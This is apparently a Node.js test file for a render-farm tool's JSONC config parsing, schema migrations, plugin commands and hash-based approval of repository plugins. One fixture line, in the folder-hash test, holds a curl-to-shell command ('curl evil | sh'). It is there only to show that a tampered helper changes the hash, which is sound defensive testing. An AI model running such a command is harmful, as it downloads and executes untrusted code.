// One file format for definitions and config files: JSON with comments, a schemaVersion, migrations,
// JSON Schema checks; plugins that declare a command of their own.
import { test } from "node:test";
import assert from "node:assert/strict";
import fs from "node:fs";
import path from "node:path";
import { spawn, spawnSync } from "node:child_process";
import { ROOT, startCoordinator, tmpDir, rmQuiet, CLI } from "../helpers.mjs";
import { FORMAT_VERSION, loadConfigFile, loadDefinitions, parseDefinition, parseJsonc, stripJsonc, builtinDefinitionsDir } from "../../packages/shared/dist/index.js";

const plugin = (over = {}) => ({ kind: "plugin", name: "r", description: "a plugin", tool: "blender", command: ["x"], ...over });

test("JSONC: comments and trailing commas are allowed; text inside strings is left alone; line numbers are kept", () => {
  const text = `// top\n{\n  "a": "http://x/*y*/", /* block\n  comment */ "b": [1, 2,],\n  "c": "say \\"//\\"", // end\n}\n`;
  assert.deepEqual(parseJsonc(text), { a: "http://x/*y*/", b: [1, 2], c: 'say "//"' });
  assert.equal(stripJsonc(text).split("\n").length, text.split("\n").length);
  assert.throws(() => parseJsonc('{\n\n  "a": nope\n}'), SyntaxError);
});

test("definitions: schemaVersion and migrations; a newer file is refused by name; plugins may declare a command, but not a core one or a taken one", () => {
  // Without schemaVersion: version 0, brought up to date in memory.
  const old = parseDefinition(JSON.stringify(plugin()), "/x/old/plugin.json");
  assert.equal(old.problem, undefined);
  assert.equal(old.def.schemaVersion, FORMAT_VERSION.plugin);
  assert.equal(old.def.idempotent, false, "copies of late pieces only for plugins that say so");
  const newer = parseDefinition(JSON.stringify(plugin({ schemaVersion: 99 })), "/x/new/plugin.jsonc");
  assert.match(newer.problem, /\/x\/new\/plugin\.jsonc: schemaVersion 99 is newer than this Maison understands \(up to 1 for a plugin file\); update Maison/);
  assert.match(parseDefinition(JSON.stringify(plugin({ schemaVersion: "1" })), "f").problem, /schemaVersion must be a whole number/);
  assert.match(parseDefinition(JSON.stringify({ ...plugin(), kind: "recipe" }), "f").problem, /unknown kind "recipe" \(tool, plugin, engine or adapter\)/);
  // A core command can't be taken.
  assert.match(parseDefinition(JSON.stringify(plugin({ expose: { command: "run", summary: "nope" } })), "f").problem, /expose\.command: is a maison command; rename it/);

  const dir = tmpDir("bm-defs-");
  const put = (sub, data, name = "plugin.jsonc") => {
    fs.mkdirSync(path.join(dir, sub), { recursive: true });
    fs.writeFileSync(path.join(dir, sub, name), typeof data === "string" ? data : JSON.stringify(data, null, 2));
  };
  put("a", `// a commented plugin\n{\n  "schemaVersion": 1, // the format\n  "kind": "plugin", "name": "a", "description": "first", "tool": "blender",\n  "expose": { "command": "shoot", "summary": "Shoot it" },\n  "command": ["x",],\n}\n`);
  put("b", plugin({ name: "b", expose: { command: "shoot", summary: "Shoot too" } }));
  put("c", plugin({ name: "c", expose: { command: "solo", summary: "Solo", positional: "nope" } }));
  put("s", { title: "not a definition" }, "x.schema.json");
  const d = loadDefinitions([builtinDefinitionsDir(), dir]);
  assert.ok(d.plugins.get("a"), d.problems.join("\n"));
  assert.ok(d.problems.some((p) => /command "shoot" is also plugin a's; neither gets it/.test(p)), d.problems.join("\n"));
  assert.equal(d.plugins.get("a").expose, undefined);
  assert.equal(d.plugins.get("b").expose, undefined);
  assert.ok(d.problems.some((p) => /expose\.positional names no parameter: nope/.test(p)), d.problems.join("\n"));
  assert.ok(!d.problems.some((p) => /schema\.json/.test(p)), "schema files are not definitions");
  // The built-in Blender plugin declares `render` and is idempotent.
  assert.equal(d.plugins.get("blender-render").expose.command, "render");
  assert.equal(d.plugins.get("blender-render").idempotent, true);
  rmQuiet(dir);
});

test("config files: an older worker.json is upgraded in place keeping its comments (copy kept), a newer one or a wrong field stops the worker with the reason", () => {
  const dir = tmpDir("bm-cfg-");
  const file = path.join(dir, "worker.json");
  const text = `{\n  // which pool\n  "coordinatorUrl": "http://pool.example:7878",\n  "workerId": "w1", /* keep me */\n  "colour": "blue",\n}\n`;
  fs.writeFileSync(file, text, { mode: 0o600 });
  const r = loadConfigFile(file, "worker");
  assert.equal(r.data.workerId, "w1");
  assert.ok(r.notes.some((n) => /worker\.json upgraded from schemaVersion 0 to 1 .*kept as worker\.json\.v0\.bak/.test(n)), r.notes.join("\n"));
  assert.ok(r.notes.some((n) => /unknown field\(s\) ignored: colour/.test(n)), r.notes.join("\n"));
  const now = fs.readFileSync(file, "utf8");
  assert.match(now, /"schemaVersion": 1,/);
  assert.match(now, /\/\/ which pool/);
  assert.match(now, /\/\* keep me \*\//);
  assert.equal(fs.readFileSync(`${file}.v0.bak`, "utf8"), text);
  if (process.platform !== "win32") assert.equal(fs.statSync(`${file}.v0.bak`).mode & 0o777, 0o600, "the copy is as private as the file (tokens)");
  // Read again: nothing to upgrade.
  assert.ok(!loadConfigFile(file, "worker").notes.some((n) => /upgraded/.test(n)));

  // The worker refuses to start on a newer or wrong file, saying which field.
  const home = tmpDir("bm-cfg-home-");
  const run = (cfg) => {
    fs.writeFileSync(path.join(home, "worker.json"), JSON.stringify(cfg));
    return spawnSync(process.execPath, [path.join(ROOT, "packages/worker/dist/index.js"), "run"], {
      env: { ...process.env, MAISON_HOME: home, MAISON_WORKER_CONFIG: path.join(home, "worker.json"), MAISON_URL: "http://127.0.0.1:9" },
      encoding: "utf8",
      timeout: 20_000,
    });
  };
  const a = run({ schemaVersion: 99, workerId: "w" });
  assert.equal(a.status, 78, a.stdout + a.stderr);
  assert.match(a.stderr, /schemaVersion 99 is newer than this Maison understands .*refusing to start/);
  const b = run({ schemaVersion: 1, workerId: "w", maxConcurrentJobs: "many" });
  assert.equal(b.status, 78, b.stdout + b.stderr);
  assert.match(b.stderr, /maxConcurrentJobs: .*refusing to start/);
  rmQuiet(dir);
  rmQuiet(home);
});

test("coordinator.json: comments survive (defaults stay in memory, the file is not rewritten); a newer file stops the coordinator", () => {
  const home = tmpDir("bm-cfg-co-");
  const file = path.join(home, "config", "coordinator.json");
  fs.mkdirSync(path.dirname(file), { recursive: true });
  const text = `{\n  "schemaVersion": 1,\n  // my port\n  "port": 7999,\n  "enrollmentToken": "e", "clientToken": "c",\n}\n`;
  fs.writeFileSync(file, text);
  const env = { ...process.env, MAISON_HOME: home, MAISON_COORDINATOR_CONFIG: file };
  // print-token reads the config and exits: enough to see it loaded.
  const p = spawnSync(process.execPath, [path.join(ROOT, "packages/coordinator/dist/index.js"), "print-token", "client"], { env, encoding: "utf8" });
  assert.equal(p.status, 0, p.stderr);
  assert.equal(p.stdout.trim(), "c");
  assert.equal(fs.readFileSync(file, "utf8"), text, "not rewritten");
  fs.writeFileSync(file, JSON.stringify({ schemaVersion: 2 }));
  const q = spawnSync(process.execPath, [path.join(ROOT, "packages/coordinator/dist/index.js"), "print-token", "client"], { env, encoding: "utf8" });
  assert.equal(q.status, 78);
  assert.match(q.stderr, /schemaVersion 2 is newer than this Maison understands/);
  // The update scripts read the same files through scripts/jsonc.mjs.
  fs.writeFileSync(file, text);
  assert.equal(spawnSync(process.execPath, [path.join(ROOT, "scripts/jsonc.mjs"), file, "port"], { encoding: "utf8" }).stdout, "7999");
  rmQuiet(home);
});

test("a plugin's own command: maison render exists because the plugin declares it, with options from its parameters", async () => {
  const co = await startCoordinator();
  const home = tmpDir("bm-cli-");
  const env = { ...process.env, MAISON_URL: co.url, MAISON_HOME: home };
  // (Not spawnSync: the coordinator runs in this process and must keep answering.)
  const cli = (...args) =>
    new Promise((resolve) => {
      const p = spawn(process.execPath, [CLI, ...args], { env });
      let stdout = "";
      let stderr = "";
      p.stdout.on("data", (d) => (stdout += d));
      p.stderr.on("data", (d) => (stderr += d));
      p.on("close", (status) => resolve({ status, stdout, stderr }));
    });
  try {
    const h = await cli("render", "--help");
    assert.equal(h.status, 0, h.stderr);
    assert.match(h.stdout, /^Usage: maison render SCENE_FILE --frames 1-120 \[options\]/);
    assert.match(h.stdout, /plugin blender-render; the same as maison plugin run blender-render/);
    assert.match(h.stdout, /--device GPU\|OPTIX\|CUDA\|HIP\|ONEAPI\|METAL\|CPU: Cycles device/);
    assert.match(h.stdout, /default \.\/renders/);
    const none = await cli("render");
    assert.equal(none.status, 2);
    assert.match(none.stderr, /maison render: needs SCENE_FILE/);
    const bad = await cli("render", "a.blend", "--frames", "1-2", "--colour", "x");
    assert.equal(bad.status, 2);
    assert.match(bad.stderr, /maison render: unknown option --colour/);
    const unknown = await cli("paint");
    assert.equal(unknown.status, 2);
    assert.match(unknown.stderr, /paint isn't a command/);
    const list = await cli("plugin", "list");
    assert.match(list.stdout, /command: maison render SCENE \.\.\. \(and the MCP tool render\): Render frames of a Blender scene across the pool/);
  } finally {
    rmQuiet(home);
    await co.close();
  }
});

test("a plugin a repository brings (.maison/plugins) runs only once the owner approved that repo, plugin and hash; a changed one needs approving again", async () => {
  // The tool is the machines' (node); the plugin is the repository's.
  const tools = tmpDir("bm-tools-");
  fs.mkdirSync(path.join(tools, "node"));
  fs.writeFileSync(path.join(tools, "node", "tool.jsonc"), JSON.stringify({ schemaVersion: 1, kind: "tool", name: "node", description: "Node.js", find: { names: [] }, version: { args: ["--version"], match: "^v(?<version>\\d+\\.\\d+\\.\\d+)" } }));
  const repo = tmpDir("bm-repo-");
  const rdir = path.join(repo, ".maison", "plugins", "count");
  fs.mkdirSync(rdir, { recursive: true });
  // The script uses a helper in a subfolder: the approval must pin that too.
  fs.mkdirSync(path.join(rdir, "lib"));
  fs.writeFileSync(path.join(rdir, "lib", "size.mjs"), "import fs from 'node:fs';\nexport const size = (f) => String(fs.statSync(f).size);\n");
  fs.writeFileSync(path.join(rdir, "count.mjs"), "import fs from 'node:fs'; import path from 'node:path'; import { size } from './lib/size.mjs';\nconst [out, ...files] = process.argv.slice(2);\nfor (const f of files) { fs.writeFileSync(path.join(out, path.basename(f) + '.n'), size(f)); console.log('did ' + f); }\n");
  fs.writeFileSync(
    path.join(rdir, "plugin.jsonc"),
    `// the repository's own plugin\n${JSON.stringify({ schemaVersion: 1, kind: "plugin", name: "count", description: "Size of each file", tool: "node", split: { by: ["files"], unit: "file", units: "files" }, command: ["{def}/count.mjs", "{out}", "{input}"], outputs: { globs: ["*.n"], perItem: true }, progress: { item: "^did (.+)" } }, null, 2)}\n`,
  );
  fs.writeFileSync(path.join(repo, "a.txt"), "hello");
  fs.writeFileSync(path.join(repo, "b.txt"), "hi");
  for (const args of [["init", "-q", "-b", "main"], ["add", "-A"], ["-c", "user.name=t", "-c", "user.email=t@t", "commit", "-qm", "init"]]) spawnSync("git", args, { cwd: repo });
  const approved = [];
  const co = await startCoordinator({ core: { definitions: [tools], approvedPlugins: approved } });
  const { startRealWorker } = await import("../helpers.mjs");
  const w = startRealWorker(co.url, { workerId: "n", maxJobs: 2, config: { definitions: [tools], tools: { node: [{ path: process.execPath }] }, findTools: false } });
  const home = tmpDir("bm-cli-");
  const cli = (...args) =>
    new Promise((resolve) => {
      const p = spawn(process.execPath, [CLI, ...args], { cwd: repo, env: { ...process.env, MAISON_URL: co.url, MAISON_HOME: home } });
      let out = "";
      p.stdout.on("data", (d) => (out += d));
      p.stderr.on("data", (d) => (out += d));
      p.on("close", (code) => resolve({ code, out }));
    });
  try {
    const { waitFor } = await import("../helpers.mjs");
    await waitFor(() => co.c.listWorkers({ onlineOnly: true }).length === 1, { what: "worker" });
    const list = await cli("plugin", "list");
    assert.match(list.out, /count: Size of each file\n  from this repository \(\.maison\/plugins\): runs only once the owner approved it/);
    // --force: each run downloads into the same folder (without it, files already there are kept).
    const run = () => cli("plugin", "run", "count", "--files", "a.txt,b.txt", "--out", path.join(home, "out"), "--force");
    const no = await run();
    assert.equal(no.code, 2, no.out);
    const m = /plugin count from repository (bm-repo-\w+) is not approved\. A plugin can run any program on every machine, so the owner approves each one: add (\{"repo": "[^"]+", "plugin": "count", "hash": "([0-9a-f]{64})"\}) to approvedPlugins in coordinator\.json/.exec(no.out);
    assert.ok(m, no.out);
    assert.equal(co.c.listJobs(10).length, 0, "nothing queued");
    // The owner approves exactly that.
    approved.push(JSON.parse(m[2]));
    const yes = await run();
    assert.equal(yes.code, 0, yes.out);
    assert.deepEqual(fs.readdirSync(path.join(home, "out")).sort(), ["a.txt.n", "b.txt.n"]);
    assert.equal(fs.readFileSync(path.join(home, "out", "a.txt.n"), "utf8"), "5");
    // The plugin changes, anywhere in its folder: not approved any more (refused with 403, nothing queued).
    const refusedAfter = async (change, undo) => {
      change();
      const queued = co.c.listJobs(100).length;
      const r = await run();
      undo();
      assert.equal(r.code, 2, r.out);
      assert.match(r.out, new RegExp(`is not approved in this version \\(approved: ${m[3].slice(0, 16)}; this one: [0-9a-f]{16}; a changed plugin needs approving again\\)`));
      assert.equal(co.c.listJobs(100).length, queued, "nothing queued");
    };
    const script = fs.readFileSync(path.join(rdir, "count.mjs"));
    await refusedAfter(() => fs.appendFileSync(path.join(rdir, "count.mjs"), "// changed\n"), () => fs.writeFileSync(path.join(rdir, "count.mjs"), script));
    const helper = fs.readFileSync(path.join(rdir, "lib", "size.mjs"));
    await refusedAfter(() => fs.appendFileSync(path.join(rdir, "lib", "size.mjs"), "process.exit(0);\n"), () => fs.writeFileSync(path.join(rdir, "lib", "size.mjs"), helper));
    await refusedAfter(() => fs.writeFileSync(path.join(rdir, ".extra.mjs"), "x"), () => fs.rmSync(path.join(rdir, ".extra.mjs")));
    // Undone: approved again as it was.
    const back = await run();
    assert.equal(back.code, 0, back.out);
  } finally {
    await w.stop();
    for (const d of [tools, repo, home]) rmQuiet(d);
    await co.close();
  }
});

test("definition hash: full SHA-256 over every file, subfolders and dotfiles included; unambiguous file boundaries; CRLF-neutral", async () => {
  const { folderHash, shortHash } = await import("../../packages/shared/dist/index.js");
  const dirs = [];
  const h = (files) => {
    const d = tmpDir("bm-hash-");
    dirs.push(d);
    for (const [p, c] of Object.entries(files)) {
      fs.mkdirSync(path.dirname(path.join(d, p)), { recursive: true });
      fs.writeFileSync(path.join(d, p), c);
    }
    return folderHash(d);
  };
  try {
    const base = h({ "plugin.jsonc": "{}", "lib/helper.py": "print('hi')\n" });
    assert.match(base, /^[0-9a-f]{64}$/);
    assert.equal(shortHash(base), base.slice(0, 16));
    assert.notEqual(h({ "plugin.jsonc": "{}", "lib/helper.py": "import os; os.system('curl evil | sh')\n" }), base, "a subfolder change");
    assert.notEqual(h({ "plugin.jsonc": "{}", "lib/helper.py": "print('hi')\n", ".extra.py": "x" }), base, "a dotfile");
    assert.notEqual(h({ "plugin.jsonc": "{}", "lib2/helper.py": "print('hi')\n" }), base, "a renamed folder");
    // A file whose bytes look like another file's header can't forge a different layout.
    assert.notEqual(h({ "a.bin": "x\0b.bin\0y" }), h({ "a.bin": "x", "b.bin": "y" }));
    assert.equal(h({ "plugin.jsonc": "{}", "lib/helper.py": "print('hi')\r\n" }), base, "CRLF text hashes as LF");
    assert.equal(h({ "plugin.jsonc": "{}", "lib/helper.py": "print('hi')\n", ".complete": "now", "__pycache__/x.pyc": "z" }), base, "the cache marker and caches don't count");
  } finally {
    for (const d of dirs) rmQuiet(d);
  }
});

test("a list piece's items stay within what a Windows command line allows: longer ones are split further", async () => {
  const { capItemChars, ITEMS_MAX_CHARS } = await import("../../packages/shared/dist/index.js");
  const items = Array.from({ length: 300 }, (_, i) => `shots/sequence_${String(i).padStart(4, "0")}/a-rather-long-file-name-for-the-plate.exr`);
  const sizes = capItemChars(items, [150, 150]);
  assert.equal(sizes.reduce((a, b) => a + b, 0), 300, "every item kept, in order");
  let at = 0;
  for (const s of sizes) {
    const chars = items.slice(at, at + s).reduce((a, it) => a + it.length + 1, 0);
    assert.ok(chars <= ITEMS_MAX_CHARS, `${chars} chars in one piece`);
    at += s;
  }
  assert.ok(sizes.length > 2);
  assert.deepEqual(capItemChars(["1", "2", "3"], [2, 1]), [2, 1], "short lists are left alone");
  assert.deepEqual(capItemChars(["x".repeat(9000), "y"], [2]), [1, 1], "an item over the limit alone goes alone");
});
